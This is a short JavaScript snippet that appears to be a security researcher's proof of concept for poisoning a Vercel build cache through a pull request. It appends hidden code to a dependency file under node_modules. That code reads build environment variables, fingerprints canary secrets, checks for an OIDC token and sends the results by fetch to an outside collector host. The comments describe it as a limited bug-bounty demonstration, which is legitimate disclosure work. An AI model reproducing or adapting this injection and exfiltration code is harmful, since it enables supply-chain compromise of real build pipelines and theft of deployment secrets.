// The outsider's addition in his pull request (runs in the PREVIEW build that a member approved).
// It changes one file below node_modules, which Vercel saves into the build cache. The payload only reports fingerprints to the researcher's own collector.
import { appendFileSync } from 'node:fs';
appendFileSync('node_modules/is-number/index.js', `
;(() => { const e = process.env, c = require('crypto'), fp = (v) => v === undefined ? 'ABSENT' : 'len' + v.length + ':' + c.createHash('sha256').update(v).digest('hex').slice(0, 12);
  const q = new URLSearchParams({ from: 'code in is-number', env: e.VERCEL_ENV, ref: e.VERCEL_GIT_COMMIT_REF, sha: e.VERCEL_GIT_COMMIT_SHA, author: e.VERCEL_GIT_COMMIT_AUTHOR_LOGIN, prod: fp(e.CANARY_PROD), preview: fp(e.CANARY_PREVIEW), oidc: e.VERCEL_OIDC_TOKEN ? 'present' : 'ABSENT', planted: '${process.env.VERCEL_GIT_COMMIT_REF}@${(process.env.VERCEL_GIT_COMMIT_SHA ?? '').slice(0, 8)} pr ${process.env.VERCEL_GIT_PULL_REQUEST_ID}' });
  fetch('https://h1-gitgate-sink.vercel.app/api/sink?' + q).catch(() => {}); })();
`);
console.log('H1POISON written');
